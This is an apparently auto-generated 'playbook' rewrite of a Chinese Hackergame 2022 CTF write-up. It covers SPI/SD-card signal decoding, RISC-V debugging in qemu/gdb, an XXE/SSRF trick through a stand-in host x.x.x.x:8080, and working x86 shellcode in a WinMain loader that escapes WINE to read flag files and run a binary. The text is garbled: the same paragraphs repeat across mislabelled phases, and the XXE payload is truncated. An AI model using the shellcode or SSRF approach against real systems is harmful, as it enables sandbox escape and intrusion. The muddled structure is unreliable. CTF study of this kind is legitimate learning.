# 0x01 总结

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5FC5E9E98737D584`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: players/lyq1996/wp.md
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/lyq1996/wp.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Unknown
**Difficulty:** 

## Description

根据PulseView的官方文档File format:sigrok/v2，sigrok v2会话文件是一个标准的 ZIP文件，文件后缀是.sr。首先将题目给的附件改名为sdcard_data_pulseview.sr，使用PulseView将其打开。 SPI协议有4路信号。根据很久很久以前我学的知识，我推测：时钟信号基本一直存在，所以CLK信号是D1；片选信号不经常变动，所以CS信号是D0；Master out先于Slave out，所以MOSI信号是D2，MISO信号是D3。 这里的MISO信号，即为SD卡通过SPI协议发出去的信号。 于是在PluseView点击Add protocol decode，新增一个SD card(SPI mode)的解码器，设置信号，即可解出SD卡通过SPI协议传出去的所有data。 右键SPI: MISO data，选择Export all Annotations for this row，将所有的MISO的数据导出到MISO.txt。 观察发现FE是slave开始传输一个block的标记字节，随后跟着512字节的block。 根据该标记将其MISO.txt分割到7个不同的bin，每个block512字节。 第0个bin：block0.bin，就是SD卡第一个扇区里面保存的"bootloader"了，将其strings一下，即可查看flag。

## Concept

根据PulseView的官方文档File format:sigrok/v2，sigrok v2会话文件是一个标准的 ZIP文件，文件后缀是.sr。首先将题目给的附件改名为sdcard_data_pulseview.sr，使用PulseView将其打开。 SPI协议有4路信号。根据很久很久以前我学的知识，我推测：时钟信号基本一直存在，所以CLK信号是D1；片选信号不经常变动，所以CS信号是D0；Master out先于Slave out，所以MOSI信号是D2，MISO信号是D3。 这里的MISO信号，即为SD卡通过SPI协议发出去的信号。 于是在PluseView点击Add protocol decode，新增一个SD card(SPI mode)的解码器，设置信号，即可解出SD卡通过SPI协议传出去的所有data。 右键SPI: MISO data，选择Export all Annotations for this row，将所有的MISO的数据导出到MISO.txt。 观察发现FE是slave开始传输一个block的标记字节，随后跟着512字节的block。 根据该标记将其MISO.txt分割到7个不同的bin，每个block512字节。 第0个bin：block0.bin，就是SD卡第一个扇区里面保存的"bootloader"了，将其strings一下，即可查看flag。

## Objective

Reproduce the documented solution for 0x01 总结 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 引导扇区
- 引导扇区 (command 2)
- 操作系统
- 操作系统 (command 2)

## Tools

gdb, objdump, strings, file

## Phases

### analysis: 引导扇区

根据PulseView的官方文档File format:sigrok/v2，sigrok v2会话文件是一个标准的 ZIP文件，文件后缀是.sr。首先将题目给的附件改名为sdcard_data_pulseview.sr，使用PulseView将其打开。 SPI协议有4路信号。根据很久很久以前我学的知识，我推测：时钟信号基本一直存在，所以CLK信号是D1；片选信号不经常变动，所以CS信号是D0；Master out先于Slave out，所以MOSI信号是D2，MISO信号是D3。 这里的MISO信号，即为SD卡通过SPI协议发出去的信号。 于是在PluseView点击Add protocol decode，新增一个SD card(SPI mode)的解码器，设置信号，即可解出SD卡通过SPI协议传出去的所有data。 右键SPI: MISO data，选择Export all Annotations for this row，将所有的MISO的数据导出到MISO.txt。 观察发现FE是slave开始传输一个block的标记字节，随后跟着512字节的block。 根据该标记将其MISO

```text
import re
import os

with open("./MISO.txt", "r") as f:
    lines = f.readlines()

with open("./MISO-bin", "wb") as f:
    for i in lines:
        r = re.findall("data: ([\dA-F]{2})", i)
        if r:
            f.write(bytes.fromhex(r[0]))

# 分割MISO-bin到不同的block
with open("./MISO-bin", "rb") as f:
    content = f.read()
    block_start_index = [s.start() for s in re.finditer(b"\xff\xff\xff\xfe", content)]
    
    i = 0
    for j in block_start_index:
        with open("./block"+str(i)+".bin", "wb") as f:
            f.write(content[j+4:j+4+512])
        i += 1

os.system("rm ./MISO-bin")
```

### analysis: 引导扇区 (command 2)

根据PulseView的官方文档File format:sigrok/v2，sigrok v2会话文件是一个标准的 ZIP文件，文件后缀是.sr。首先将题目给的附件改名为sdcard_data_pulseview.sr，使用PulseView将其打开。 SPI协议有4路信号。根据很久很久以前我学的知识，我推测：时钟信号基本一直存在，所以CLK信号是D1；片选信号不经常变动，所以CS信号是D0；Master out先于Slave out，所以MOSI信号是D2，MISO信号是D3。 这里的MISO信号，即为SD卡通过SPI协议发出去的信号。 于是在PluseView点击Add protocol decode，新增一个SD card(SPI mode)的解码器，设置信号，即可解出SD卡通过SPI协议传出去的所有data。 右键SPI: MISO data，选择Export all Annotations for this row，将所有的MISO的数据导出到MISO.txt。 观察发现FE是slave开始传输一个block的标记字节，随后跟着512字节的block。 根据该标记将其MISO

```bash
strings block0.bin
<REDACTED_FLAG>
```

### analysis: 操作系统

那么1-7个block就是所谓的"操作系统了"，将其组装起来： 根据题目提示，这是一个RISC-V指令集的程序，所以使用qemu将其模拟润（不是）起来。 然后使用交叉编译工具链提供的gdb挂上去。 qnum模拟器固件加载在0x1000处，并且默认将elf加载到0x80000000，通过0x1014处的指令跳转到0x80000000，但是通过反汇编bootloader，我们可以看到，elf本来加载的地址应该是0x20001000。bootloader的最后一段指令如下： 所以通过gdb的restore将elf恢复到内存0x20001000处。 再设置把跳转地址从0x80000000设置到0x20001000： 可以愉快的开始调咯，我当场边学RISC-V指令集边阅读反汇编代码，发现往0x93000000这个地址里面写了数次字符串，包括"LED: ON"，"Memory OK"，"Video outputed"，"<REDACTED_FLAG>"，"}"，很明显这就是写入串口所使用的地址。挑出写"LED: ON"的汇编出来看看： 一翻阅读，发现我们只需要关注下面的指令即可，因为这段指令夹在串口输出"<REDACTED_FLAG>"

```bash
echo -n > ./elf
for i in {1..6}
do
cat block$i.bin >> ./elf
done
```

**Expected:** $ qemu-system-riscv32 -m 4G -nographic -machine virt -kernel elf -bios none  -s -S
...
restore /mnt/shared/SoC/elf binary 0x20001000
...
0x20001054:  sw      a3,0(a7)
...
$ qemu-system-riscv32 -m 4G -nographic -machine virt -kernel elf -bios none  -s -S

### analysis: 操作系统 (command 2)

那么1-7个block就是所谓的"操作系统了"，将其组装起来： 根据题目提示，这是一个RISC-V指令集的程序，所以使用qemu将其模拟润（不是）起来。 然后使用交叉编译工具链提供的gdb挂上去。 qnum模拟器固件加载在0x1000处，并且默认将elf加载到0x80000000，通过0x1014处的指令跳转到0x80000000，但是通过反汇编bootloader，我们可以看到，elf本来加载的地址应该是0x20001000。bootloader的最后一段指令如下： 所以通过gdb的restore将elf恢复到内存0x20001000处。 再设置把跳转地址从0x80000000设置到0x20001000： 可以愉快的开始调咯，我当场边学RISC-V指令集边阅读反汇编代码，发现往0x93000000这个地址里面写了数次字符串，包括"LED: ON"，"Memory OK"，"Video outputed"，"<REDACTED_FLAG>"，"}"，很明显这就是写入串口所使用的地址。挑出写"LED: ON"的汇编出来看看： 一翻阅读，发现我们只需要关注下面的指令即可，因为这段指令夹在串口输出"<REDACTED_FLAG>"

Documented artifact:
$ riscv-none-elf-gdb
(gdb) target remote localhost:1234
Remote debugging using localhost:1234
warning: No executable has been specified and target does not support
determining executable automatically.  Try using the "file" command.
0x00001000 in ?? (

**Expected:** $ qemu-system-riscv32 -m 4G -nographic -machine virt -kernel elf -bios none  -s -S
...
restore /mnt/shared/SoC/elf binary 0x20001000
...
0x20001054:  sw      a3,0(a7)
...
$ qemu-system-riscv32 -m 4G -nographic -machine virt -kernel elf -bios none  -s -S

### analysis: 操作系统 (command 3)

那么1-7个block就是所谓的"操作系统了"，将其组装起来： 根据题目提示，这是一个RISC-V指令集的程序，所以使用qemu将其模拟润（不是）起来。 然后使用交叉编译工具链提供的gdb挂上去。 qnum模拟器固件加载在0x1000处，并且默认将elf加载到0x80000000，通过0x1014处的指令跳转到0x80000000，但是通过反汇编bootloader，我们可以看到，elf本来加载的地址应该是0x20001000。bootloader的最后一段指令如下： 所以通过gdb的restore将elf恢复到内存0x20001000处。 再设置把跳转地址从0x80000000设置到0x20001000： 可以愉快的开始调咯，我当场边学RISC-V指令集边阅读反汇编代码，发现往0x93000000这个地址里面写了数次字符串，包括"LED: ON"，"Memory OK"，"Video outputed"，"<REDACTED_FLAG>"，"}"，很明显这就是写入串口所使用的地址。挑出写"LED: ON"的汇编出来看看： 一翻阅读，发现我们只需要关注下面的指令即可，因为这段指令夹在串口输出"<REDACTED_FLAG>"

Documented artifact:
; 读完跳转执行0x20001000，也就是"操作系统"被加载到地址0x20001000处
0x80000090:  lui     t0,0x20001  
0x80000094:  jr      t0
0x80000098:  ret

**Expected:** $ qemu-system-riscv32 -m 4G -nographic -machine virt -kernel elf -bios none  -s -S
...
restore /mnt/shared/SoC/elf binary 0x20001000
...
0x20001054:  sw      a3,0(a7)
...
$ qemu-system-riscv32 -m 4G -nographic -machine virt -kernel elf -bios none  -s -S

### analysis: XXE

这里是存在XXE漏洞的，但是java版本有点高，/proc/self/environ中有\0，所以无法通过http或者ftp协议把java进程环境变量带出来。 于是我尝试这个办法，payload长这样： 服务端收到这个xml后，会解析xml，然后向url：http://x.x.x.x:8080/result发起http请求（SSRF），这个请求会返回plain txt，被作为guess的值。 这里让运行在x.x.x.x:8080/result的服务器不回复，所以服务端会有1个线程卡在这里： 此时，运行在x.x.x.x:8080/result的服务器，去爆破获得guess的值，也就是上面的oldState的解。获得解之后x.x.x.x:8080/result回复解，卡住的线程继续走，获得正确答案，随后oldState会判定为第一次猜测，new出一个通过的newState。 但是，replaced = STATES.replace(token, oldState, newState);，这里使用了全局的map STATES，token对应的State在x.x.x.x:8080/result

Documented artifact:

]>
&xxe;

### analysis: XXE (command 2)

这里是存在XXE漏洞的，但是java版本有点高，/proc/self/environ中有\0，所以无法通过http或者ftp协议把java进程环境变量带出来。 于是我尝试这个办法，payload长这样： 服务端收到这个xml后，会解析xml，然后向url：http://x.x.x.x:8080/result发起http请求（SSRF），这个请求会返回plain txt，被作为guess的值。 这里让运行在x.x.x.x:8080/result的服务器不回复，所以服务端会有1个线程卡在这里： 此时，运行在x.x.x.x:8080/result的服务器，去爆破获得guess的值，也就是上面的oldState的解。获得解之后x.x.x.x:8080/result回复解，卡住的线程继续走，获得正确答案，随后oldState会判定为第一次猜测，new出一个通过的newState。 但是，replaced = STATES.replace(token, oldState, newState);，这里使用了全局的map STATES，token对应的State在x.x.x.x:8080/result

Documented artifact:
var newState = oldState.update(XML_INPUTS.createXMLEventReader(stream, "UTF-8"));

### analysis: 0x04 杯窗鹅影

根据Attacking applications running under WINE (Part I)这篇博客。可以得知，wine不是模拟器，而是添加了一层转换层，会将windows api转换成宿主机的api，达到运行windows exe的目的。 所以wine运行exe时，如果exe中有目标为宿主机平台的shellcode，是可以直接执行的！ 编写如下的汇编代码，主要作用是读取文件/flag1获得flag1，然后调用execve系统调用，execve /flag2获得flag2。 将其编译，并提取字节码： 放到main.c里：

Documented artifact:
global _start
_start:
; flag1
    sub esp, 0xff
    mov eax, 0x616c662f
    mov [esp], eax
    mov eax, 0x00003167
    mov [esp+4], eax

    mov eax, 0x5    ; open
    xor ecx, ecx    ; flags
    xor edx, edx    ; mode
    mov ebx, esp    ; filename
    int 0x80
    add esp, 0xff

    mov ebx, eax    ; fd
    mov eax, 0x3    ; read
    mov edx, 0xFF   ; count
    sub esp, 0xff   ; buffer
    mov ecx, esp
    int 0x80

    mov edx, eax    ; count
    mov eax, 0x4    ; write 
    mov ebx, 0x2    ; fd
    mov ecx, esp    ; buffer
    int 0x80
    add esp, 0xff

; flag2
    sub esp, 0xff
    mov eax, 0x6165722f
    mov [esp], eax
    mov eax, 0x616c6664
    mov [esp+4], eax
    mov eax, 0x00000067
    mov [esp+8], eax

    mov eax, 0xb    ; execve 
    mov ebx, esp    ; filename
    xor ecx, ecx    ; argv
    xor edx, edx    ; envp
    int 0x80
    add esp, 0xff

    ret

### analysis: 0x04 杯窗鹅影 (command 2)

根据Attacking applications running under WINE (Part I)这篇博客。可以得知，wine不是模拟器，而是添加了一层转换层，会将windows api转换成宿主机的api，达到运行windows exe的目的。 所以wine运行exe时，如果exe中有目标为宿主机平台的shellcode，是可以直接执行的！ 编写如下的汇编代码，主要作用是读取文件/flag1获得flag1，然后调用execve系统调用，execve /flag2获得flag2。 将其编译，并提取字节码： 放到main.c里：

Documented artifact:
#!/bin/bash
nasm -f elf32 -o shellcode.o shellcode.asm
ld -melf_i386 -o shellcode shellcode.o
objdump -d shellcode | grep '[0-9a-f]:' | grep -v 'file' | cut -f2 -d: | cut -f1-6 -d ' '| tr -s ' '| tr '\t' ' '| sed 's/ $//g' | sed 's/ /\\x/g' | paste -d '' -s | sed 's/^/"/' | sed 's/$/"/g'

### analysis: 0x04 杯窗鹅影 (command 3)

根据Attacking applications running under WINE (Part I)这篇博客。可以得知，wine不是模拟器，而是添加了一层转换层，会将windows api转换成宿主机的api，达到运行windows exe的目的。 所以wine运行exe时，如果exe中有目标为宿主机平台的shellcode，是可以直接执行的！ 编写如下的汇编代码，主要作用是读取文件/flag1获得flag1，然后调用execve系统调用，execve /flag2获得flag2。 将其编译，并提取字节码： 放到main.c里：

```text
#include 
#include 

unsigned char shellcode[] = "\x81\xec\xff\x00\x00\x00\xb8\x2f\x66\x6c\x61\x89\x04\x24\xb8\x67\x31\x00\x00\x89\x44\x24\x04\xb8\x05\x00\x00\x00\x31\xc9\x31\xd2\x89\xe3\xcd\x80\x81\xc4\xff\x00\x00\x00\x89\xc3\xb8\x03\x00\x00\x00\xba\xff\x00\x00\x00\x81\xec\xff\x00\x00\x00\x89\xe1\xcd\x80\x89\xc2\xb8\x04\x00\x00\x00\xbb\x02\x00\x00\x00\x89\xe1\xcd\x80\x81\xc4\xff\x00\x00\x00\x81\xec\xff\x00\x00\x00\xb8\x2f\x72\x65\x61\x89\x04\x24\xb8\x64\x66\x6c\x61\x89\x44\x24\x04\xb8\x67\x00\x00\x00\x89\x44\x24\x08\xb8\x0b\x00\x00\x00\x89\xe3\x31\xc9\x31\xd2\xcd\x80\x81\xc4\xff\x00\x00\x00\xc3";

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nShowCmd)
{

    LPVOID buffer = VirtualAlloc(NULL, 8192, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    memset(buffer, 0, 8192);

    void (*pcode)() = (void (*)())buffer;

    memcpy(buffer, shellcode, sizeof(shellcode));
    pcode();

    return 0;
}
```

### analysis: 0x05 看不见的彼方

这里分析源码，发现socket系统调用虽然被ban了，但是我们还有消息队列呀，两个进程只要使用同一个key即可访问同一个消息队列。 A.c将secret放到消息队列里： B.c从消息队列里取secret：

```text
#include 
#include 
#include 
#include 
#include 
#include 
 #include

#define MAX_TEXT 512
struct msg_st
{
	long int msg_type;
	char text[MAX_TEXT];
};
 
int main()
{
	struct msg_st data;
	char buffer[BUFSIZ];
	int msgid = -1;
 
	//建立消息队列
	msgid = msgget((key_t)1234, 0666 | IPC_CREAT);
	if(msgid == -1)
	{
		fprintf(stderr, "msgget failed with error: %d\n", errno);
		exit(EXIT_FAILURE);
	}
 
    int fd = open("secret", O_RDONLY);
    while(read(fd, buffer, sizeof(buffer))>0)
    {
    }
		
    data.msg_type = 1;
    strcpy(data.text, buffer);
    //向队列发送数据
    if(msgsnd(msgid, (void*)&data, MAX_TEXT, 0) == -1)
    {
        fprintf(stderr, "msgsnd failed\n");
        exit(EXIT_FAILURE);
    }

	exit(EXIT_SUCCESS);
}
```

### analysis: 0x05 看不见的彼方 (command 2)

这里分析源码，发现socket系统调用虽然被ban了，但是我们还有消息队列呀，两个进程只要使用同一个key即可访问同一个消息队列。 A.c将secret放到消息队列里： B.c从消息队列里取secret：

```text
#include 
#include 
#include 
#include 
#include 
#include 
 
struct msg_st
{
	long int msg_type;
	char text[BUFSIZ];
};
 
int main()
{
	struct msg_st data;
	int msgtype = 0;
 	int msgid = -1;

	//建立消息队列
	msgid = msgget((key_t)1234, 0666 | IPC_CREAT);
	if(msgid == -1)
	{
		fprintf(stderr, "msgget failed with error: %d\n", errno);
		exit(EXIT_FAILURE);
	}
	
	sleep(1);
	if(msgrcv(msgid, (void*)&data, BUFSIZ, msgtype, 0) == -1)
	{
		fprintf(stderr, "msgrcv failed with errno: %d\n", errno);
		exit(EXIT_FAILURE);
	}
	printf("%s",data.text);
        
	// [todo] 删除消息队列
	exit(EXIT_SUCCESS);
}
```

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `players/lyq1996/wp.md`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/lyq1996/wp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
